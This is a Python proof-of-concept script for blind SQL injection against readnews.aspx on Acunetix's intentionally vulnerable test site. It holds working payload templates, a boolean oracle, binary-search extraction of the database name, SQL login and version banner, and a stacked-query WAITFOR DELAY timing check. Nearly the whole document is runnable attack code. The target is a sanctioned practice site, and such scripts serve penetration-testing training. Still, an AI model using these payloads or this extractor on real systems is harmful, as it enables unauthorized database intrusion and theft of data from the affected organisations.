#!/usr/bin/env python3
"""
PoC: Boolean-based blind SQL injection in readnews.aspx?id
Target: http://testaspnet.vulnweb.com/readnews.aspx (Acunetix test site, explicitly vulnerable by design)

Oracle:
  TRUE  -> payload returns row id=1, page body ~13.7 KB
  FALSE -> subquery errors, application returns empty body (0 B)

Payload template (parameter replace, no quotes needed):
  id=(SELECT (CASE WHEN (<CONDITION>) THEN 1 ELSE (SELECT 8760 UNION SELECT 6081) END))

Confirmed prerequisites:
  - id=1                        -> 13504 B  (normal)
  - CASE WHEN (4454=4454)       -> 13768 B  (TRUE  -> row returned)
  - CASE WHEN (4454=4455)       -> 0 B      (FALSE -> error, empty body)
  - id=1;WAITFOR DELAY '0:0:5'-- -> +5.0 s  (stacked query executes)

Run:  python3 poc_blind_sqli_readnews.py
"""
import sys, time, urllib.parse, urllib.request

BASE = "http://testaspnet.vulnweb.com/readnews.aspx"
TRUE_MIN = 5000          # TRUE responses are >5 KB, FALSE is 0
PAUSE = 0.4              # be polite to the test host

def _body_size(payload):
    q = urllib.parse.urlencode({"id": payload})
    url = "%s?%s" % (BASE, q)
    try:
        with urllib.request.urlopen(url, timeout=25) as r:
            return len(r.read()), r.status
    except urllib.error.HTTPError as e:
        return len(e.read() or b""), e.code
    except Exception as e:
        return -1, str(e)[:60]

def is_true(condition):
    """Return True when the injected condition evaluates true on the DB."""
    payload = ("(SELECT (CASE WHEN (%s) THEN 1 "
               "ELSE (SELECT 8760 UNION SELECT 6081) END))" % condition)
    size, code = _body_size(payload)
    time.sleep(PAUSE)
    return size >= TRUE_MIN

def extract(expr, max_len=40):
    """Binary-search one character at a time out of an SQL expression."""
    out = ""
    for pos in range(1, max_len + 1):
        if not is_true("ASCII(SUBSTRING((%s),%d,1))>0" % (expr, pos)):
            break                                  # end of string
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if is_true("ASCII(SUBSTRING((%s),%d,1))>%d" % (expr, pos, mid)):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
        sys.stdout.write(out[-1]); sys.stdout.flush()
    print()
    return out

if __name__ == "__main__":
    print("[*] Step 1: verify the oracle")
    t = is_true("4454=4454")
    f = is_true("4454=4455")
    print("    TRUE  condition -> %s" % t)
    print("    FALSE condition -> %s" % f)
    if not (t and not f):
        print("[!] Oracle not reproducible, aborting"); sys.exit(1)
    print("[+] Oracle confirmed: boolean differential works\n")

    print("[*] Step 2: extract the database name")
    db = extract("DB_NAME()")
    print("[+] DB_NAME() = %r\n" % db)

    print("[*] Step 3: extract the SQL login")
    usr = extract("SUSER_SNAME()")
    print("[+] SUSER_SNAME() = %r\n" % usr)

    print("[*] Step 4: extract the server version banner")
    ver = extract("@@VERSION", max_len=8)
    print("[+] @@VERSION (first 8 chars) = %r\n" % ver)

    print("[*] Step 5: time-based confirmation via stacked query")
    t0 = time.time(); _body_size("1"); d0 = time.time() - t0
    t1 = time.time(); _body_size("1;WAITFOR DELAY '0:0:3'--"); d1 = time.time() - t1
    print("    baseline %.2f s | WAITFOR 3s -> %.2f s" % (d0, d1))
    if d1 - d0 > 2.0:
        print("[+] Stacked-query injection confirmed (delay observed)")
    else:
        print("[?] Delay not observed on this attempt")
